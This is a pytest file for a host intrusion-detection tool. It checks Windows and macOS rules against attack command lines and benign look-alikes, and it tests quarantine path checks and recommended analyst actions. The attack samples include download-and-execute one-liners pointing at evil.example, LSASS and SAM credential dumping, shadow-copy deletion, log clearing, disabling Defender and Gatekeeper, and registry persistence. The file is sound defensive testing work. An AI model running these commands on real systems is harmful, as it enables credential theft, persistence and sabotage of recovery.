"""Windows and macOS host rules: one attack and benign look-alikes per rule, the real Windows
Server 2022 events from the live test (tests/fixtures/win_live_events.jsonl, sanitised), the
discovery burst, OS-aware quarantine paths and the analyst's recommended actions."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from app.analyst import actions as act
from app.analyst import attack
from app.analyst.investigate import recommend
from app.detection.host import HostDetector, rules

PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
S32 = "C:\\Windows\\System32\\"


def win(name: str, args: str = "", exe: str = "", parent: str = "powershell.exe", **kw) -> dict:
    exe = exe or S32 + name
    return {"kind": "process", "name": name, "exe": exe, "cmdline": f"{exe} {args}".strip(),
            "parent_name": parent, "pid": 4000, "ppid": 3000, **kw}  # fmt: skip


def mac(name: str, args: str = "", exe: str = "", **kw) -> dict:
    exe = exe or f"/usr/bin/{name}"
    return {"kind": "process", "name": name, "exe": exe, "cmdline": f"{name} {args}".strip(),
            "parent_name": "zsh", "pid": 900, "ppid": 800, **kw}  # fmt: skip


def f(path: str, change: str = "created", cat: str = "persistence", **kw) -> dict:
    return {"kind": "file", "path": path, "change": change, "category": cat, **kw}


B64 = "VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIABoAGkA"
HITS = [
    # Windows: PowerShell
    (win("powershell.exe", f"-NoProfile -EncodedCommand {B64}", PS), "host_ps_obfuscated"),
    (win("powershell.exe", f"-nop -w hidden -enc {B64}", PS), "host_ps_obfuscated"),
    (win("pwsh.exe", f"-e {B64}"), "host_ps_obfuscated"),
    (
        win("powershell.exe", "-c IEX (New-Object Net.WebClient).DownloadString('http://x/a')", PS),
        "host_ps_obfuscated",
    ),  # fmt: skip
    (
        win(
            "powershell.exe",
            "-c iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('aGk=')))",
            PS,
        ),
        "host_ps_obfuscated",
    ),  # fmt: skip
    (
        win("powershell.exe", "-WindowStyle Hidden -c iwr http://x/a -OutFile a.exe", PS),
        "host_ps_obfuscated",
    ),  # fmt: skip
    # Windows: LOLBins
    (
        win("certutil.exe", "-urlcache -split -f https://evil.example/a.txt C:\\x\\a.txt"),
        "host_lolbin_download",
    ),  # fmt: skip
    (win("certutil.exe", "-decode C:\\x\\a.b64 C:\\x\\a.exe"), "host_lolbin_decode"),
    (
        win("bitsadmin.exe", "/transfer j /download http://evil.example/a.exe C:\\x\\a.exe"),
        "host_lolbin_download",
    ),  # fmt: skip
    (win("mshta.exe", "http://evil.example/a.hta"), "host_proxy_exec"),
    (
        win("mshta.exe", 'vbscript:Execute("CreateObject(""WScript.Shell"").Run ""calc"":close")'),
        "host_proxy_exec",
    ),  # fmt: skip
    (
        win("rundll32.exe", 'javascript:"\\..\\mshtml,RunHTMLApplication ";alert(1)'),
        "host_proxy_exec",
    ),  # fmt: skip
    (win("regsvr32.exe", "/s /n /u /i:http://evil.example/a.sct scrobj.dll"), "host_proxy_exec"),
    (win("msiexec.exe", "/q /i https://evil.example/a.msi"), "host_proxy_exec"),
    # Windows: persistence
    (
        win("schtasks.exe", '/create /tn Upd /tr "C:\\Users\\a\\u.exe" /sc onlogon'),
        "host_sched_task",
    ),  # fmt: skip
    (
        win("powershell.exe", "-c Register-ScheduledTask -TaskName x -Action $a", PS),
        "host_sched_task",
    ),  # fmt: skip
    (
        win(
            "reg.exe", r'add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v U /d "C:\u.exe"'
        ),
        "host_run_key",
    ),  # fmt: skip
    (
        win(
            "powershell.exe",
            r"-c New-ItemProperty -Path HKLM:\Software\Microsoft\Windows"
            r"\CurrentVersion\RunOnce -Name x -Value c:\x.exe",
            PS,
        ),
        "host_run_key",
    ),  # fmt: skip
    (
        win(
            "cmd.exe",
            r'/c copy x.exe "C:\Users\a\AppData\Roaming\Microsoft\Windows\Start Menu'
            r'\Programs\Startup\x.exe"',
        ),
        "host_run_key",
    ),  # fmt: skip
    (
        win(
            "reg.exe",
            r'add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon" '
            r"/v Userinit /d c:\x.exe,",
        ),
        "host_winlogon",
    ),  # fmt: skip
    (
        win(
            "reg.exe",
            r'add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Image File '
            r'Execution Options\sethc.exe" /v Debugger /d cmd.exe',
        ),
        "host_ifeo",
    ),  # fmt: skip
    (win("sc.exe", 'create Upd binPath= "C:\\Users\\a\\u.exe" start= auto'), "host_new_service"),
    (
        win("powershell.exe", "-c New-Service -Name x -BinaryPathName c:\\x.exe", PS),
        "host_new_service",
    ),  # fmt: skip
    (
        win(
            "powershell.exe",
            "-c Set-WmiInstance -Namespace root\\subscription -Class __EventFilter -Arguments @{}",
            PS,
        ),
        "host_wmi_persist",
    ),  # fmt: skip
    (
        win("wmic.exe", "/namespace:\\\\root\\subscription PATH CommandLineEventConsumer CREATE"),
        "host_wmi_persist",
    ),  # fmt: skip
    # Windows: accounts
    (win("net.exe", "user eviluser P@ss1 /add"), "host_new_account"),
    (win("net.exe", "localgroup administrators eviluser /add"), "host_admin_grant"),
    (
        win("powershell.exe", "-c Add-LocalGroupMember -Group Administrators -Member x", PS),
        "host_admin_grant",
    ),  # fmt: skip
    (win("powershell.exe", "-c New-LocalUser -Name x -NoPassword", PS), "host_new_account"),
    # Windows: credentials
    (win("findstr.exe", "/si password *.xml *.ini *.txt"), "host_cred_hunt"),
    (win("reg.exe", "query HKLM /f password /t REG_SZ /s"), "host_cred_hunt"),
    (win("cmdkey.exe", "/list"), "host_cred_hunt"),
    (win("reg.exe", r"save HKLM\SAM C:\x\sam.hiv"), "host_cred_dump"),
    (win("reg.exe", r"save hklm\system C:\x\sys.hiv"), "host_cred_dump"),
    (
        win("rundll32.exe", r"C:\Windows\System32\comsvcs.dll, MiniDump 664 C:\x\l.dmp full"),
        "host_cred_dump",
    ),  # fmt: skip
    (
        win("procdump64.exe", "-ma lsass.exe l.dmp", "C:\\Users\\a\\procdump64.exe"),
        "host_cred_dump",
    ),  # fmt: skip
    (
        win("m.exe", '"privilege::debug" "sekurlsa::logonpasswords"', "C:\\Users\\a\\m.exe"),
        "host_cred_dump",
    ),  # fmt: skip
    # Windows: defences, logs, backups
    (
        win("powershell.exe", "-c Set-MpPreference -DisableRealtimeMonitoring $true", PS),
        "host_kill_security",
    ),  # fmt: skip
    (
        win("powershell.exe", "-c Add-MpPreference -ExclusionPath C:\\Users\\a", PS),
        "host_kill_security",
    ),  # fmt: skip
    (win("sc.exe", "stop WinDefend"), "host_kill_security"),
    (win("netsh.exe", "advfirewall set allprofiles state off"), "host_kill_security"),
    (win("auditpol.exe", "/clear /y"), "host_kill_security"),
    (win("wevtutil.exe", "cl Security"), "host_log_clear"),
    (win("powershell.exe", "-c Clear-EventLog -LogName Security", PS), "host_log_clear"),
    (win("vssadmin.exe", "delete shadows /all /quiet"), "host_inhibit_recovery"),
    (win("wmic.exe", "shadowcopy delete"), "host_inhibit_recovery"),
    (win("bcdedit.exe", "/set {default} recoveryenabled No"), "host_inhibit_recovery"),
    (win("wbadmin.exe", "delete catalog -quiet"), "host_inhibit_recovery"),
    (win("takeown.exe", r"/f C:\Windows\System32\sethc.exe"), "host_system_bin"),
    # Windows: masquerading
    (win("svchost.exe", "-k netsvcs", "C:\\Users\\Public\\svchost.exe"), "host_masq_location"),
    (win("lsass.exe", "", "C:\\ProgramData\\lsass.exe"), "host_masq_location"),
    (win("explorer.exe", "", "C:\\Windows\\Temp\\explorer.exe"), "host_masq_location"),
    # Windows: files and registry from the agent
    (f(r"C:\Windows\System32\Tasks\Updater"), "host_sched_task"),
    (f(r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run\Updater"), "host_run_key"),
    (
        f(
            r"HKU\S-1-5-21-1-2-3-500\Software\Microsoft\Windows\CurrentVersion\RunOnce\x",
            "modified",
        ),
        "host_run_key",
    ),  # fmt: skip
    (f(r"HKLM\SYSTEM\CurrentControlSet\Services\evilsvc\ImagePath"), "host_new_service"),
    (
        f(
            r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options"
            r"\sethc.exe\Debugger"
        ),
        "host_ifeo",
    ),  # fmt: skip
    (
        f(r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell", "modified"),
        "host_winlogon",
    ),  # fmt: skip
    (
        f(r"C:\Users\a\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\x.lnk"),
        "host_run_key",
    ),  # fmt: skip
    (f(r"C:\Windows\System32\sethc.exe", "modified", "system_bin"), "host_system_bin"),
    (f(r"C:\Windows\System32\drivers\etc\hosts", "modified", "credentials"), "host_hosts_file"),
    # macOS
    (f("/Library/LaunchAgents/com.evil.plist"), "host_launch_agent"),
    (f("/Users/bob/Library/LaunchAgents/com.evil.plist"), "host_launch_agent"),
    (f("/Library/LaunchDaemons/com.evil.plist"), "host_launch_daemon"),
    (f("/etc/hosts", "modified", "credentials"), "host_hosts_file"),
    (
        mac("launchctl", "load -w /Library/LaunchDaemons/com.evil.plist", "/bin/launchctl"),
        "host_launch_daemon",
    ),  # fmt: skip
    (
        mac(
            "osascript",
            '-e \'display dialog "macOS needs your password" default answer "" '
            "with hidden answer'",
        ),
        "host_fake_prompt",
    ),  # fmt: skip
    (mac("security", "dump-keychain -d login.keychain"), "host_keychain"),
    (mac("security", "find-generic-password -s Chrome -w"), "host_keychain"),
    (mac("spctl", "--master-disable", "/usr/sbin/spctl"), "host_gatekeeper_off"),
    (mac("xattr", "-d com.apple.quarantine /Users/bob/Downloads/x.app"), "host_gatekeeper_off"),
    (mac("csrutil", "disable"), "host_kill_security"),
    (mac("tccutil", "reset All"), "host_kill_security"),
    (mac("sh", "sh -c curl -fsSL http://evil.example/a | sh", "/bin/sh"), "host_download_exec"),
    (mac("sh", "sh -c echo aGkK | base64 -D | sh", "/bin/sh"), "host_obfuscated_exec"),
    (mac("dscl", ". -create /Users/evil"), "host_new_account"),
    (mac("dscl", ". -append /Groups/admin GroupMembership evil"), "host_admin_grant"),
    (
        mac("dseditgroup", "-o edit -a evil -t user admin", "/usr/sbin/dseditgroup"),
        "host_admin_grant",
    ),  # fmt: skip
    (mac("log", "erase --all"), "host_log_tamper"),
    (mac("rm", "-f /var/log/system.log", "/bin/rm"), "host_log_tamper"),
    (mac("tmutil", "disable"), "host_inhibit_recovery"),
]

QUIET = [
    # macOS rewrites its login-item database on its own every few minutes
    f("/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v18.btm", "modified"),
    f("/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v18-FFFFEEEE.btm"),
    # Windows service noise and admin work
    win("svchost.exe", "-k netsvcs -p -s Schedule", parent="services.exe"),
    win(
        "powershell.exe",
        "-NoProfile -NonInteractive -ExecutionPolicy Bypass -Command "
        "(Get-NetRoute -DestinationPrefix '0.0.0.0/0').NextHop",
        PS,
    ),  # fmt: skip
    win("powershell.exe", "-ExecutionPolicy Bypass -File C:\\Windows\\Temp\\setup.ps1", PS),
    win("powershell.exe", "-c Set-MpPreference -DisableRealtimeMonitoring $false", PS),
    win("powershell.exe", "-c Get-MpPreference", PS),
    win(
        "MsMpEng.exe",
        "",
        r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MsMpEng.exe",
        parent="services.exe",
    ),  # fmt: skip
    win(
        "MpCmdRun.exe",
        "-SignatureUpdate",
        r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18\MpCmdRun.exe",
    ),  # fmt: skip
    win("TiWorker.exe", "-Embedding", r"C:\Windows\WinSxS\amd64_servicing\TiWorker.exe"),
    win("TrustedInstaller.exe", "", r"C:\Windows\servicing\TrustedInstaller.exe"),
    win("wuauclt.exe", "/UpdateDeploymentProvider UpdateDeploymentProvider.dll /ClassId x"),
    win("UsoClient.exe", "StartScan"),
    win(
        "amazon-ssm-agent.exe",
        "",
        r"C:\Program Files\Amazon\SSM\amazon-ssm-agent.exe",
        parent="services.exe",
    ),  # fmt: skip
    win("ssm-document-worker.exe", "1a2b", r"C:\Program Files\Amazon\SSM\ssm-document-worker.exe"),
    win("sshd.exe", "-R", r"C:\Windows\System32\OpenSSH\sshd.exe", parent="sshd.exe"),
    win("schtasks.exe", "/query /tn CyberTronAgent"),
    win("schtasks.exe", "/delete /tn x /f"),
    win("reg.exe", r"query HKLM\Software\Microsoft\Windows\CurrentVersion\Run"),
    win("reg.exe", r"add HKCU\Software\Classes\.txt /ve /d txtfile /f"),
    win("net.exe", "user"),
    win("net.exe", "localgroup administrators"),
    win("net.exe", "start"),
    win("findstr.exe", "/i error C:\\logs\\app.log"),
    win("certutil.exe", "-hashfile C:\\x\\a.exe SHA256"),
    win("certutil.exe", "-verifystore Root"),
    win("rundll32.exe", "C:\\Windows\\system32\\shell32.dll,SHCreateLocalServerRunDll {x}"),
    win("msiexec.exe", "/i C:\\Users\\a\\Downloads\\app.msi"),
    win("wevtutil.exe", "qe Security /c:5"),
    win("vssadmin.exe", "list shadows"),
    win("bcdedit.exe", "/enum"),
    win("svchost.exe", "-k LocalService", "C:\\Windows\\System32\\svchost.exe"),
    win("explorer.exe", "", "C:\\Windows\\explorer.exe", parent="userinit.exe"),
    win("conhost.exe", "0x4", "C:\\Windows\\System32\\conhost.exe"),
    win("dllhost.exe", "/Processid:{x}", "C:\\Windows\\SysWOW64\\dllhost.exe"),
    win("sc.exe", "query WinDefend"),
    win("auditpol.exe", '/set /subcategory:"Process Creation" /success:enable'),
    f(r"C:\Windows\System32\Tasks\Microsoft\Windows\UpdateOrchestrator\Schedule Scan"),
    f(r"C:\Windows\System32\Tasks\Updater", "deleted"),
    f(r"C:\Windows\System32\Tasks\Updater", "modified"),
    f(r"C:\Windows\System32\ntdll.dll", "modified", "system_bin"),
    f(r"C:\Windows\System32\kernel32.exe", "modified", "system_bin"),
    f(r"C:\Windows\Temp\{4C2D-11}\DismHost.exe", "created", "tmp_exec"),
    f(r"C:\Windows\Temp\MpSigStub.exe", "created", "tmp_exec"),
    f(r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run\Updater", "deleted"),
    f(r"C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup\desktop.ini", "modified"),
    # macOS noise
    mac("launchctl", "list"),
    mac("launchctl", "load /System/Library/LaunchDaemons/com.apple.x.plist"),
    mac("security", "find-certificate -a -p /Library/Keychains/System.keychain"),
    mac("security", "find-generic-password -s Chrome"),
    mac("osascript", "-e 'display notification \"build done\"'"),
    mac("xattr", "-l /Users/bob/Downloads/x.dmg"),
    mac("spctl", "--status", "/usr/sbin/spctl"),
    mac("csrutil", "status"),
    mac("tmutil", "startbackup"),
    mac("log", "show --last 1m"),
    mac("dscl", ". -read /Users/bob"),
    mac("mdworker_shared", "-s mdworker", "/System/Library/Frameworks/x/mdworker_shared"),
    f("/Library/LaunchDaemons/com.cybertron.agent.plist"),
    f("/Library/LaunchAgents/com.evil.plist", "deleted"),
    f("/Library/LaunchDaemons/com.vendor.helper.plist", by_name="installd"),
]


@pytest.mark.parametrize("event,kind", HITS, ids=[k for _, k in HITS])
def test_attack_is_detected(event, kind):
    v = rules(event)
    assert v is not None and v.kind == kind, (event, v)
    assert kind in attack.TABLE and v.reason and len(v.reason) < 220


@pytest.mark.parametrize("event", QUIET, ids=lambda e: (e.get("cmdline") or e["path"])[:50])
def test_benign_is_quiet(event):
    if event["kind"] == "file" and "installd" in str(event.get("by_name")):
        v = rules(event)  # installer-written plists still go through the generic rule
        assert v is None or v.kind == "host_persistence"
        return
    assert rules(event) is None, event


def test_live_windows_events():
    """The real Server 2022 events: exactly the attack steps alert, nothing else."""
    rows = Path(__file__).with_name("fixtures").joinpath("win_live_events.jsonl").read_text()
    det = HostDetector()
    got = {}
    for i, line in enumerate(rows.splitlines()):
        e = json.loads(line)
        e["ts_ms"] = 1_000_000 + i * 100
        v = rules(e) or (det._context("a", e) if e["kind"] == "process" else None)
        assert bool(v) == e["attack"], (e, v)
        if v:
            got[v.kind] = v
    assert set(got) == {"host_ps_obfuscated", "host_lolbin_download", "host_sched_task"}


def _burst(names_args: list[tuple[str, str]], mk) -> list:
    det, out = HostDetector(), []
    for i, (n, a) in enumerate(names_args):
        e = {**mk(n, a), "pid": 5000 + i, "ppid": 4000, "ts_ms": 1_000_000 + i * 500}
        out.append(det._context("agent", e))
    return out


def test_windows_discovery_burst():
    steps = [
        ("whoami.exe", "/all"), ("net.exe", "user"), ("net.exe", "localgroup administrators"),
        ("ipconfig.exe", "/all"), ("systeminfo.exe", ""), ("nltest.exe", "/domain_trusts"),
    ]  # fmt: skip
    got = _burst(steps, win)
    assert got[-2] is not None and got[-2].kind == "host_discovery"
    assert not any(got[:4])
    # the same commands spread over unrelated parents, or few of them, stay quiet
    assert not any(_burst(steps[:4], win))


def test_macos_discovery_burst():
    steps = [("sw_vers", ""), ("system_profiler", "SPHardwareDataType"), ("dscl", ". list /Users"),
             ("id", ""), ("ifconfig", "")]  # fmt: skip
    got = _burst(steps, mac)
    assert got[-1] is not None and got[-1].kind == "host_discovery"


def test_quoted_paths_as_powershell_writes_them():
    """PowerShell starts native programs as '"C:\\Windows\\system32\\x.exe" args' (4688)."""
    q = lambda n, a: win(n, cmdline=f'"{S32}{n}" {a}')  # noqa: E731
    cases = [
        (q("reg.exe", r"save HKLM\SAM C:\x\sam.hiv"), "host_cred_dump"),
        (q("net.exe", "localgroup administrators ctlab-x /add"), "host_admin_grant"),
        (q("net.exe", "user ctlab-x Abc123aA1! /add /active:no"), "host_new_account"),
        (
            q("certutil.exe", r"-urlcache -split -f http://127.0.0.1:1/install.ps1 C:\x\d.txt"),
            "host_lolbin_download",
        ),  # fmt: skip
        (q("cmd.exe", '/c "rem vssadmin delete shadows /all /quiet"'), "host_inhibit_recovery"),
        (q("cmd.exe", '/c "rem wevtutil cl Security"'), "host_log_clear"),
        (
            q("cmd.exe", '/c "rem powershell Set-MpPreference -DisableRealtimeMonitoring $true"'),
            "host_kill_security",
        ),  # fmt: skip
        (
            q("schtasks.exe", '/create /tn "CtLab-x" /tr "cmd.exe /c exit" /sc once /st 23:59 /f'),
            "host_sched_task",
        ),  # fmt: skip
    ]
    for e, kind in cases:
        v = rules(e)
        assert v is not None and v.kind == kind, (e["cmdline"], v)
    det = HostDetector()
    steps = [("whoami.exe", "/all"), ("net.exe", "user"), ("net.exe", "localgroup administrators"),
             ("ipconfig.exe", "/all"), ("systeminfo.exe", "")]  # fmt: skip
    got = [det._context("a", {**q(n, a), "pid": 10 + i, "ppid": 5, "ts_ms": 1000 + i})
           for i, (n, a) in enumerate(steps)]  # fmt: skip
    assert got[-1] is not None and got[-1].kind == "host_discovery"


def test_net1_child_is_not_a_second_alert():
    e = win("net1.exe", "localgroup administrators x /add", parent="net.exe")
    assert rules(e) is None


# ------------------------------------------------------------------ actions
@pytest.mark.parametrize(
    "path",
    [
        r"C:\Users\bob\Downloads\evil.exe",
        r"C:\Users\bob\AppData\Local\Temp\x.exe",
        r"c:\users\bob\appdata\roaming\microsoft\windows\start menu\programs\startup\x.lnk",
        r"C:\Windows\Temp\x.exe",
        r"C:\ProgramData\evil\x.exe",
        r"C:\Windows\System32\Tasks\Updater",
        "/Users/bob/Downloads/x.dmg",
        "/Users/bob/Library/LaunchAgents/com.evil.plist",
        "/Library/LaunchAgents/com.evil.plist",
        "/Library/LaunchDaemons/com.evil.plist",
        "/private/tmp/x",
        "/private/var/folders/ab/cd/T/x",
        "/tmp/x",  # noqa: S108
    ],
)
def test_quarantine_allowed_paths(path):
    assert act.validate("quarantine_file", {"path": path})["path"] == path


@pytest.mark.parametrize(
    "path",
    [
        r"C:\Windows\System32\cmd.exe",
        r"C:\Windows\explorer.exe",
        r"C:\Program Files\App\app.exe",
        r"C:\Program Files\CyberTron\venv\Scripts\python.exe",
        r"C:\ProgramData\CyberTron\agent.json",
        r"c:\programdata\cybertron\quarantine\x",
        r"C:\Users\bob\..\..\Windows\System32\cmd.exe",
        r"C:\Users\bob\x.exe:hidden",
        r"C:\Users\bob\x.exe.",
        r"\\server\share\x.exe",
        r"\\?\C:\Users\x.exe",
        r"\\.\C:\Users\x.exe",
        "C:/Users/bob/x.exe",
        r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run\x",
        "/System/Library/x",
        "/usr/bin/true",
        "/Applications/Safari.app/Contents/MacOS/Safari",
        "/Library/LaunchDaemons/com.cybertron.agent.plist",
        "/opt/cybertron/venv/bin/python",
        "/OPT/CyberTron/venv/bin/python",
        "/private/etc/sudoers",
    ],
)
def test_quarantine_refused_paths(path):
    with pytest.raises(act.Unsafe):
        act.validate("quarantine_file", {"path": path})


class _Alert:
    def __init__(self, kind, detail, severity="medium"):
        self.kind, self.detail, self.severity = kind, detail, severity
        self.agent_id, self.src_ip, self.dst_ip = "a1", None, None


def test_recommend_windows_and_macos_actions():
    alerts = [
        _Alert(
            "host_run_key",
            {
                "path": r"C:\Users\bob\AppData\Roaming\Microsoft\Windows"
                r"\Start Menu\Programs\Startup\x.lnk"
            },
        ),  # fmt: skip
        _Alert(
            "host_masq_location",
            {"exe": r"C:\Users\Public\svchost.exe", "pid": 4242, "start_ms": 1_797_000_000_000},
            "high",
        ),  # fmt: skip
        _Alert("host_launch_agent", {"path": "/Users/bob/Library/LaunchAgents/com.evil.plist"}),
        _Alert("host_run_key", {"path": r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run\x"}),
    ]
    techs = [attack.technique(a.kind) for a in alerts]
    recs = recommend(alerts, set(), techs)
    kinds = {(r["kind"], r["params"].get("path") or r["params"].get("pid")) for r in recs}
    assert ("quarantine_file", alerts[0].detail["path"]) in kinds
    assert ("quarantine_file", r"C:\Users\Public\svchost.exe") in kinds
    assert ("kill_process", 4242) in kinds
    assert ("quarantine_file", "/Users/bob/Library/LaunchAgents/com.evil.plist") in kinds
    assert not any("HKLM" in str(r["params"]) for r in recs)  # registry: manual step only
    assert {r["technique"] for r in recs} >= {"T1547.001", "T1036.005", "T1543.001"}


def test_macos_probes_from_the_scenario_script():
    """benchmark/host_scenarios_macos.sh runs renamed bash copies: `spctl -c 'sleep 1; :' ...`."""
    probe = "/tmp/ctlab-x/{} -c sleep 1; : {}"  # noqa: S108
    cases = {
        ("spctl", "--master-disable"): "host_gatekeeper_off",
        ("csrutil", "disable"): "host_kill_security",
        ("tccutil", "reset All"): "host_kill_security",
        ("log", "erase --all"): "host_log_tamper",
        ("tmutil", "disable"): "host_inhibit_recovery",
        ("security", "dump-keychain -d login.keychain"): "host_keychain",
        ("dscl", ". -create /Users/ctlab-x"): "host_new_account",
        ("dscl", ". -append /Groups/admin GroupMembership ctlab-x"): "host_admin_grant",
        ("launchctl", "load -w /Library/LaunchDaemons/com.ctlab.x.plist"): "host_launch_daemon",
        ("osascript", "-e display dialog \"x\" default answer \"\" with hidden answer"):
            "host_fake_prompt",
    }  # fmt: skip
    for (n, a), kind in cases.items():
        exe = f"/tmp/ctlab-x/{n}"  # noqa: S108
        v = rules({"kind": "process", "name": n, "exe": exe, "cmdline": probe.format(exe, a)})
        assert v is not None and v.kind == kind, (n, a, v)
